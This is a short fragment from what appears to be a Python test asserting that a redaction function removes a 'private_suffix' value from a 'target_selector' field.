        "private_suffix" not in redact_evidence({"target_selector": structured})["target_selector"]
    )
